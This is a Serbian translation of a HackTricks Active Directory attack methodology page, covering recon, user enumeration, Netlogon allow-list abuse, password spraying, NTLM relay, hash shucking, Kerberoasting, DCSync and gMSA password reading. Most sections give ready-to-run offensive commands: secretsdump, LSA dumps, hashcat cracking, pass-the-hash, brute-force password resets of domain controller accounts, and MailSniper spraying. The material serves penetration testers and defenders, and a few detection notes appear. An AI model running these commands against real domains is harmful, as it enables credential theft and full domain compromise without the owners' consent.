# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodologija za Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Osnovni pregled

**Active Directory** je temeljna tehnologija koja **mrežnim administratorima** omogućava da efikasno kreiraju i upravljaju **domenima**, **korisnicima** i **objektima** u okviru mreže. Osmišljen je tako da može da se prilagođava različitim razmerama, olakšavajući organizaciju velikog broja korisnika u upravljive **grupe** i **podgrupe**, uz kontrolu **prava pristupa** na različitim nivoima.

Struktura sistema **Active Directory** sastoji se od tri osnovna sloja: **domena**, **stabala** i **šuma**. **Domen** obuhvata skup objekata, kao što su **korisnici** ili **uređaji**, koji dele zajedničku bazu podataka. **Stabla** su grupe tih domena povezane zajedničkom strukturom, a **šuma** predstavlja skup više stabala, povezanih **odnosima poverenja**, čime se formira najviši sloj organizacione strukture. Na svakom od ovih nivoa mogu se dodeliti posebna **prava pristupa** i **komunikacije** .

Ključni pojmovi u okviru **Active Directory** obuhvataju:

1. **Direktorijum** – Sadrži sve informacije koje se odnose na objekte sistema Active Directory.
2. **Objekat** – Označava entitete u direktorijumu, uključujući **korisnike**, **grupe** ili **deljene fascikle**.
3. **Domen** – Služi kao kontejner za objekte direktorijuma; više domena može da postoji u okviru jedne **šume**, pri čemu svaki održava sopstveni skup objekata.
4. **Stablo** – Grupa domena koji dele zajednički korenski domen.
5. **Šuma** – Najviši nivo organizacione strukture u sistemu Active Directory, sastavljen od nekoliko stabala povezanih **odnosima poverenja** .

**Active Directory Domain Services (AD DS)** obuhvata niz usluga ključnih za centralizovano upravljanje i komunikaciju u mreži. Te usluge obuhvataju:

1. **Usluge domena** – Centralizuju skladištenje podataka i upravljaju interakcijama između **korisnika** i **domena**, uključujući funkcije **autentifikacije** i **pretrage** .
2. **Usluge sertifikata** – Nadgledaju kreiranje, distribuciju i upravljanje bezbednim **digitalnim sertifikatima**.
3. **Usluge lakog direktorijuma** – Podržavaju aplikacije koje koriste direktorijum putem **LDAP protokola**.
4. **Usluge federacije direktorijuma** – Omogućavaju **jedinstvenu prijavu** radi autentifikacije korisnika u više veb-aplikacija tokom jedne sesije.
5. **Upravljanje pravima** – Pomaže u zaštiti materijala zaštićenog autorskim pravima tako što reguliše njegovu neovlašćenu distribuciju i upotrebu.
6. **DNS usluga** – Ključna za razrešavanje **imena domena**.

Detaljnije objašnjenje potražite ovde: [**TechTerms – definicija sistema Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos autentifikacija**

Da biste naučili kako da **napadnete AD** , morate veoma dobro da **razumete** **proces Kerberos autentifikacije**.\
[**Pročitajte ovu stranicu ako još uvek ne znate kako ovo funkcioniše.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Podsetnik

Možete poneti mnogo toga na [https://wadcoms.github.io/](https://wadcoms.github.io) da biste brzo pregledali koje komande možete da pokrenete za enumeraciju/eksploataciju AD-a.

> [!WARNING]
> Kerberos komunikacija obično **zahteva potpuno kvalifikovano ime domena (FQDN)** kako bi klijent mogao da pribavi tiket za odgovarajući SPN. Pristupanje računaru putem IP adrese obično dovodi do korišćenja NTLM-a umesto Kerberosa.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Izviđanje Active Directory-ja (bez akreditiva/sesija)

Ako imate pristup AD okruženju, ali nemate akreditive/sesije, možete:

- **Testirati bezbednost mreže:**
  - Skenirajte mrežu, pronađite računare i otvorene portove, pa pokušajte da **iskoristite ranjivosti** ili **izvučete akreditive** iz njih (na primer, [štampači mogu biti veoma zanimljive mete](ad-information-in-printers.md)).
  - Enumeracija DNS-a može otkriti informacije o ključnim serverima u domenu, kao što su veb-serveri, štampači, deljeni resursi, VPN, mediji itd.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Pogledajte opštu [**metodologiju testiranja bezbednosti**](../../generic-methodologies-and-resources/pentesting-methodology.md) da biste saznali više o tome kako se ovo radi.
- **Proverite da li SMB servisi dozvoljavaju null i Guest pristup** (ovo neće funkcionisati u novijim verzijama Windowsa):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Detaljnije uputstvo o enumeraciji SMB servera možete pronaći ovde:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Enumerišite LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Detaljnije uputstvo o enumeraciji LDAP-a možete pronaći ovde (obratite **posebnu pažnju na anonimni pristup**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Otrovanje mreže**
  - Prikupite akreditive [**lažnim predstavljanjem servisa pomoću alata Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Pristupite računaru [**zloupotrebom napada sa prosleđivanjem**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Prikupite akreditive **izlaganjem** [**lažnih UPnP servisa pomoću evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP-a**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Prikupite korisnička imena/imena iz internih dokumenata, društvenih mreža, servisa (uglavnom veb) u domenskim okruženjima, kao i iz javno dostupnih izvora.
  - Ako pronađete puna imena zaposlenih u kompaniji, možete isprobati različite AD **konvencije za korisnička imena (**[**pročitajte ovo**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Najčešće konvencije su: _ImePrezime_, _Ime.Prezime_, _ImePre_ (3 slova od svakog), _Ime.Pre_, _IPrezime_, _I.Prezime_, _PrezimeIme_, _Prezime.Ime_, _PrezimeI_, _Prezime.I_, 3 _nasumična slova i 3 nasumična broja_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Енумерација корисника

- **Анонимна SMB/LDAP енумерација:** Погледајте странице о [**пенетрационом тестирању SMB-а**](../../network-services-pentesting/pentesting-smb/index.html) и [**пенетрационом тестирању LDAP-а**](../../network-services-pentesting/pentesting-ldap.md).
- **Енумерација помоћу Kerbrute-а**: Када се затражи **неважеће корисничко име** , сервер ће одговорити **Kerberos кодом грешке** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, што нам омогућава да утврдимо да је корисничко име неважеће. **Важећа корисничка имена** ће изазвати или одговор **TGT у AS-REP** или грешку _KRB5KDC_ERR_PREAUTH_REQUIRED_, што указује на то да корисник мора да обави претходну аутентификацију.
- **Без аутентификације преко MS-NRPC-а**: Коришћење нивоа аутентификације = 1 (без аутентификације) преко интерфејса MS-NRPC (Netlogon) на контролерима домена. Овај метод позива функцију `DsrGetDcNameEx2` након повезивања са интерфејсом MS-NRPC да би проверио да ли корисник или рачунар постоји, без икаквих акредитива. Алатка [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) имплементира овај тип енумерације. Истраживање можете пронаћи [овде](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA (Outlook Web Access) сервер**

Ако сте на мрежи пронашли један од ових сервера, можете да обавите и **енумерацију корисника на њему**. На пример, можете да употребите алатку [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Листе корисничких имена можете пронаћи у [**овом GitHub репозиторијуму**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) и у овом ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Међутим, из корака прикупљања обавештајних података, који је требало да обавите пре овога, требало би да имате **имена људи који раде у компанији** . На основу имена и презимена можете да употребите скрипту [**namemash.py**](https://gist.github.com/superkojiman/11076951) за генерисање могућих важећих корисничких имена.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Злоупотреба листе дозвољених у рањивом Netlogon каналу (Onelogon)

Чак и након што се **Zerologon** закрпи на контролеру домена, налози који су изричито стављени на листу дозвољених и даље могу бити изложени **застарелом/рањивом понашању безбедног канала Netlogon-а**. Ризична конфигурација је GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** или одговарајућа вредност регистра **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Та вредност је **безбедносни дескриптор SDDL** (погледајте [Безбедносни дескриптори](security-descriptors.md)). Сваки налог или група којима је додељен одговарајући ACE у DACL-у могу бити мета. На пример, `O:BAG:BAD:(A;;RC;;;WD)` ефективно ставља **све** на листу дозвољених.

Практични радни поступак за оператера:

1. **Утврдите принципале на листи дозвољених** тако што ћете проверити и **SYSVOL/GPO** и **регистар активног контролера домена**.
2. **Разрешите SID-ове** пронађене у SDDL-у у стварне AD кориснике/рачунаре и дајте приоритет **налозима рачунара контролера домена**, **налозима поверења** и другим привилегованим рачунарима.
3. Више пута покушајте **MS-NRPC / Netlogon аутентификацију** као налог са листе дозвољених.
4. Након успешног погађања, злоупотребите **постављање лозинке Netlogon-а** да бисте ресетовали лозинку циљног налога (јавни PoC је поставља на празан стринг).<sup>[[9]](#references)[[10]](#references)</sup>

Примери за брзу тријажу / лабораторијско окружење из јавног артефакта:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Скенер** је користан јер ефективна листа дозвољених може да се налази у **SYSVOL-у**, у **регистру** или на оба места.
- Сам пут експлоатације је важан јер **не захтева привилегије администратора домена** када се идентификује рањив налог.
- Компромитовање **налога рачунара контролера домена** , као што је `DC$`, посебно је опасно јер ресетовање те лозинке може директно да омогући шире путеве за **преузимање контроле над AD-ом** .
- **Изводљивост напада грубом силом** зависи од режима: јавни артефакт описује приступ сусретања у средини, напад грубом силом од **24 бита** када је доступан налог другог рачунара и спорије варијанте од **32 бита** .

Напомене о откривању / ојачавању безбедности:

- Проверите смернице листе дозвољених и уклоните све осим привремених изузетака за компатибилност који су изричито неопходни.
- Надгледајте догађаје **System** на контролеру домена **5827/5828/5829/5830/5831** да бисте открили рањиве Netlogon везе које се одбијају, откривају или изричито дозвољавају смерницама.
- Третирајте налоге у `VulnerableChannelAllowList` као **високоризичне** док се не уклони зависност од застареле технологије.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Познавање једног или више корисничких имена

У реду, дакле већ знате важеће корисничко име, али немате лозинке... Затим покушајте:

- [**ASREPRoast**](asreproast.md): Ако корисник **нема** атрибут _DONT_REQ_PREAUTH_ , можете **затражити AS_REP поруку** за тог корисника, која ће садржати податке шифроване изведеном вредношћу корисникове лозинке.
- [**Password Spraying**](password-spraying.md): Hajde da isprobamo naj**češće lozinke** kod svakog od otkrivenih korisnika; možda neko koristi slabu lozinku (imajte na umu smernice za lozinke!).
  - Имајте на уму да можете и да **изведете напад прскањем лозинки на OWA сервере** како бисте покушали да приступите поштанским серверима корисника.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS тровање

Можда ћете моћи да **добијете** неке изазовне **хешеве** за разбијање тако што ћете **затровати** неке протоколе **мреже**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM релеј

Набрајање Active Directory-ја пружа корисничка имена, адресе е-поште и обрасце именовања, потенцијалне хостове и услуге које се могу приморати да се аутентификују. Користите тај контекст да бисте утврдили изводљиве [**нападе прослеђивањем**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM-а и потенцијалне путеве у AD окружење.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Извиђање и провере стања за прослеђивање у NetExec-у засноване на радним просторима

- Користите **радне просторе `nxcdb`** да бисте чували стање извиђања AD-а засебно за сваки ангажман: `workspace create <name>` креира базe података SQLite за сваки протокол у `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap итд.). Мењајте приказ помоћу `proto smb|mssql|winrm`, а прикупљене тајне излистајте помоћу `creds`. Када завршите, ручно уклоните осетљиве податке: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Брзо откривање подмреже помоћу **`netexec smb <cidr>`** открива **домен**, **верзију ОС-а**, **захтеве за SMB потписивање** и **анонимни приступ**. Чланови код којих је приказано `(signing:False)` **подложни су нападима прослеђивањем**, док контролери домена често захтевају потписивање.
- Generišite **imena hostova u /etc/hosts** direktno iz NetExec izlaza kako biste olakšali ciljanje:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Kada je **SMB relay prema DC-u blokiran** zbog potpisivanja, ipak proverite stanje **LDAP-a** : `netexec ldap <dc>` ukazuje na `(signing:None)` / slabo vezivanje kanala. DC kod kog je potpisivanje SMB-a obavezno, ali je potpisivanje LDAP-a onemogućeno, i dalje je održiva meta za **LDAP relay** i zloupotrebe poput **RBCD-a bez SPN-a**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Curenje akreditiva za štampač na strani klijenta → masovna provera akreditiva domena

- Veb-interfejsi štampača ponekad **ugrađuju maskirane administratorske lozinke u HTML**. Pregled izvornog koda/alata za programere može otkriti tekstualni oblik (npr. `<input value="<password>">`), što omogućava pristup repozitorijumima za skeniranje/štampu pomoću Basic autentifikacije.
- Preuzeti poslovi štampanja mogu sadržati **dokumente za uvođenje u posao u čistom tekstu** sa lozinkama pojedinačnih korisnika. Pri testiranju sačuvajte podudarnost parova:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Krađa NTLM akreditiva

Ako možete da **pristupite drugim računarima ili deljenim resursima** pomoću **praznog ili gostujućeg korisničkog naloga** , možete da **postavite datoteke** (kao što je SCF datoteka) koje će, ako im se nekako pristupi, p**okrenuti NTLM autentifikaciju prema vama** , tako da možete da **ukradete** **NTLM izazov** i pokušate da ga razbijete:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash shucking i napadi sa NT kandidatima

**Hash shucking** tretira svaki NT heš koji već posedujete kao moguću lozinku za druge, sporije formate čiji se ključni materijal izvodi direktno iz NT heša. Umesto da grubo isprobavate duge fraze lozinki u Kerberos RC4 tiketima, NetNTLM izazovima ili keširanim akreditivima, unosite NT heševe u Hashcat režime za NT kandidate i prepuštate mu da proveri ponovnu upotrebu lozinke, a da pritom nikada ne saznate njen tekstualni oblik. Ovo je naročito efikasno nakon kompromitovanja domena, kada možete da prikupite hiljade aktuelnih i istorijskih NT heševa.<sup>[[5]](#references)</sup>

Koristite shucking kada:

- Imate skup NT heševa iz DCSync-a, SAM/SECURITY ispisa ili trezora akreditiva i želite da proverite njihovu ponovnu upotrebu u drugim domenima/šumama.
- Uhvatite Kerberos materijal zasnovan na RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM odgovore ili DCC/DCC2 blobove.
- Želite brzo da dokažete ponovnu upotrebu dugih, nerazbijivih fraza lozinki i odmah pređete na Pass-the-Hash.

Ova tehnika **ne funkcioniše** protiv tipova šifrovanja čiji ključevi nisu NT heš (npr. Kerberos etype 17/18 AES). Ako domen nameće isključivo AES, morate se vratiti na standardne režime za lozinke.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Pravljenje skupa NT heševa

- **DCSync/NTDS** – Koristite `secretsdump.py` sa istorijom da biste prikupili što veći skup NT heševa (i njihovih prethodnih vrednosti):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Unosi istorije znatno proširuju skup kandidata jer Microsoft može da sačuva do 24 prethodna heša po nalogu. Više načina za prikupljanje NTDS tajni potražite na:

{{#ref}}
dcsync.md
{{#endref}}

- **Ispisi keša krajnjih uređaja** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (ili Mimikatz `lsadump::sam /patch`) izdvaja lokalne SAM/SECURITY podatke i keširane prijave na domen (DCC/DCC2). Uklonite duplikate i dodajte te heševe na isti spisak `nt_candidates.txt`.
- **Pratite metapodatke** – Sačuvajte korisničko ime/domen iz kog potiče svaki heš (čak i ako lista reči sadrži samo heksadecimalne vrednosti). Podudarni heševi odmah vam govore koji nalog ponovo koristi lozinku kada Hashcat prikaže pronađenu lozinku.
- Dajte prednost kandidatima iz iste šume ili pouzdane šume; tako se povećava verovatnoća preklapanja pri shuckingu.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat režimi za NT kandidate

| Tip heša                                | Režim lozinke | Režim NT kandidata |
| ---------------------------------------- | ------------- | ----------------- |
| Keširani akreditivi domena (DCC)          | 1100          | 31500             |
| Keširani akreditivi domena 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ predautentifikacija      | 7500          | _N/A_             |
| Kerberos 5 тип шифровања 23 TGS-REP (Kerberoast) | 13100         | 35300             |
| Kerberos 5 тип шифровања 23 AS-REP               | 18200         | 35400             |

Notes:

- Ulazi za NT kandidate **moraju ostati neobrađeni NT heševi od 32 heksadecimalna znaka**. Isključite mehanizme za pravila (bez `-r`, bez hibridnih režima), jer izmena kvari materijal ključa kandidata.
- Ovi režimi nisu sami po sebi brži, ali je prostor NTLM ključeva (~30.000 MH/s na M3 Max) oko 100 puta brži od Kerberos RC4 (~300 MH/s). Testiranje odabrane NT liste mnogo je jeftinije od pretraživanja celog prostora lozinki u sporom formatu.
- Uvek koristite **najnoviju verziju Hashcata** (`git clone https://github.com/hashcat/hashcat && make install`), jer su režimi 31500/31600/35300/35400 nedavno objavljeni.<sup>[[7]](#references)</sup>
- Trenutno ne postoji NT režim za AS-REQ Pre-Auth, a AES etype-ovi (19600/19700) zahtevaju lozinku u otvorenom tekstu jer se njihovi ključevi izvode pomoću PBKDF2 iz lozinki kodiranih u UTF-16LE, a ne iz neobrađenih NT heševa.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Primer – Kerberoast RC4 (režim 35300)

1. Preuzmite RC4 TGS za ciljni SPN koristeći korisnika sa niskim privilegijama (detalje potražite na stranici Kerberoast):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Razložite tiket pomoću NT liste:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat izvodi RC4 ključ iz svakog NT kandidata i proverava blob `$krb5tgs$23$...`. Poklapanje potvrđuje da servisni nalog koristi jedan od vaših postojećih NT heševa.

3. Odmah pređite na PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Ako je potrebno, kasnije možete opciono oporaviti lozinku u otvorenom tekstu pomoću `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Primer – Keširani akreditivi (režim 31600)

1. Izvezite keširane prijave sa kompromitovane radne stanice:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Kopirajte DCC2 red za zanimljivog korisnika domena u `dcc2_highpriv.txt` i razložite ga:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Uspešno poklapanje daje NT heš koji je već poznat na vašem spisku, što dokazuje da keširani korisnik ponovo koristi istu lozinku. Upotrebite ga direktno za PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) ili ga razbijte grubom silom u brzom NTLM režimu da biste dobili lozinku.

Isti postupak važi za NetNTLM izazov-odgovore (`-m 27000/27100`) i DCC (`-m 31500`). Kada utvrdite poklapanje, možete pokrenuti relay, PtH preko SMB/WMI/WinRM-a ili ponovo razbijati NT heš pomoću maski/pravila van mreže.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumeracija Active Directory-ja SA akreditivima/sesijom

U ovoj fazi morate da **kompromitujete akreditive ili sesiju važećeg domenског naloga.** Ako imate neke važeće akreditive ili ljusku kao korisnik domena, **imajte na umu da su i dalje dostupne opcije za kompromitovanje drugih korisnika koje su navedene ranije**.

Pre nego što počnete sa autentifikovanom enumeracijom, upoznajte se sa **problemom dvostrukog Kerberos skoka**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Enumeracija

Kompromitovanje naloga predstavlja **važan korak u proceni domena**, jer omogućava autentifikovanu **enumeraciju Active Directory-ja**:

Što se tiče [**ASREPRoast**](asreproast.md), sada možete pronaći svakog potencijalno ranjivog korisnika, a što se tiče [**prskanja lozinki**](password-spraying.md), možete dobiti **spisak svih korisničkih imena** i isprobati lozinku kompromitovanog naloga, prazne lozinke i nove obećavajuće lozinke.

- Možete upotrebiti [**CMD za osnovno izviđanje**](../basic-cmd-for-pentesters.md#domain-info)
- Možete koristiti i [**PowerShell za izviđanje**](../basic-powershell-for-pentesters/index.html), što će biti prikrivenije
- Možete koristiti i [**PowerView**](../basic-powershell-for-pentesters/powerview.md) da biste izvukli detaljnije informacije
- Još jedan sjajan alat za izviđanje u Active Directory-ju je [**BloodHound**](bloodhound.md). **Nije naročito prikriven** (zavisno od metoda prikupljanja koje koristite), ali **ako vam to ne smeta** , svakako ga isprobajte. Pronađite gde korisnici mogu da se povežu putem RDP-a, putanje do drugih grupa itd.
  - **Други аутоматизовани алати за пописивање AD-а су:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**DNS zapisi AD-a**](ad-dns-records.md), jer mogu sadržati zanimljive informacije.
- **Alat sa grafičkim interfejsom** koji možete koristiti za enumeraciju direktorijuma jeste **AdExplorer.exe** iz paketa **SysInternal** .
- Možete pretraživati i LDAP bazu pomoću alata **ldapsearch** kako biste potražili akreditive u poljima _userPassword_ i _unixUserPassword_, pa čak i u napomenama _description_ i _info_ korisnika. Token nalik lozinci bez oznake u polju _info_ samo je kandidat: zasebno proverite njegovu namenu i važenje, a sadržaj napomena izostavite iz uobičajenog izlaza enumeracije. Pogledajte [Lozinka u komentaru AD korisnika na PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) za druge metode.
- Pregledajte **dostupne** skripte za prijavljivanje na domen i mapiranje diskova u okviru `\\<dc>\NETLOGON` ili `\\<dc>\SYSVOL\<domain>\scripts` kada imate ovlašćenje. [Microsoft dokumentuje](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) ulogu deljenog direktorijuma NETLOGON u skladištenju skripti. Prvo izlistajte nazive, a zatim pregledajte samo relevantne skripte kojima možete da pristupite i koje ne prelaze ograničenje veličine; nemojte izlistavati ceo deljeni resurs niti prikazivati vrednosti akreditiva tokom uobičajene enumeracije. Poziv funkcije [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) u PowerShell-u **ne** štiti lozinku zapisanu kao doslovna vrednost u skripti. Сам позив не доказује да је тајна уграђена у код: утврдите његов стварни улаз, а затим засебно проверите налог, ваљаност акредитива и привилегије. Скрипта за домен представља преглед удаљених дељених ресурса, одвојен од пописивања локалног хоста.
- Ако користите **Linux**, домен можете пописати и помоћу алатке [**pywerview**](https://github.com/the-useless-one/pywerview).
- Можете испробати и аутоматизоване алатке као што су:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Извлачење свих корисника домена**

  Веома је лако добити сва корисничка имена домена из оперативног система Windows (`net user /domain` ,`Get-DomainUser` или `wmic useraccount get name,sid`). У систему Linux можете користити: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` или `enum4linux -a -u "user" -p "password" <DC IP>`

> Иако овај одељак о пописивању делује кратко, ово је најважнији део свега. Отворите везе (нарочито оне за cmd, powershell, powerview и BloodHound), научите како да попишете домен и вежбајте док не стекнете сигурност. Током процене, ово ће бити кључни тренутак да пронађете пут до DA или одлучите да се ништа не може урадити.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Предвидиви унапред креирани рачунари налози -> приступ лозинци gMSA

Налози рачунара припремљени за старије начине придруживања могу задржати предвидиву почетну лозинку. Модул `pre2k` алатке NetExec идентификује карактеристичну вредност `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) и покушава да прибави Kerberos TGT користећи првих 14 знакова имена рачунара написаног малим словима, без завршног знака `$`. Ову вредност UAC-а третирајте као критеријум за избор кандидата, уместо да претпостављате да само чланство у групи **Pre-Windows 2000 Compatible Access** доказује да је лозинка слаба.<sup>[[18]](#references)[[20]](#references)</sup>

Користите аутентификовано LDAP пописивање да бисте проверили кандидате и сачували успешне TGT-ове. `ALL=True` проширује тестирање и на објекте који не одговарају подразумеваном филтеру `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Неуспешно подразумевано/NTLM повезивање **не** поништава овај налаз: тестирајте помоћу опције `-k`, FQDN-а који се разрешава на DC и сата синхронизованог са KDC-ом. Успешна покретања модула записују листе кандидата и прибављене ccaches датотеке у `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Након компромитовања рачунарског принципала, анализирајте његова угнежђена чланства у групама и излазна права. Конкретно, принципали наведени у безбедносном дескриптору атрибута `msDS-GroupMSAMembership` за gMSA могу да читају `msDS-ManagedPassword`; Излаз опције `--gmsa` алатке NetExec приказује дозвољене принципале и враћа тренутни NT хеш када је рачунар који врши аутентификацију овлашћен.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Затим процените прибављени gMSA као и сваки други акредитив: проверите чланство у локалним/доменским групама, права за пријављивање, SPN-ове, делегацију и доступне сервисе пре него што покушате pass-the-hash. Овај начин преузимања заснован на ACL-у разликује се од приступа [Golden gMSA/dMSA](golden-dmsa-gmsa.md), који изводи управљане лозинке након компромитовања основног KDS кључа.<sup>[[20]](#references)</sup>

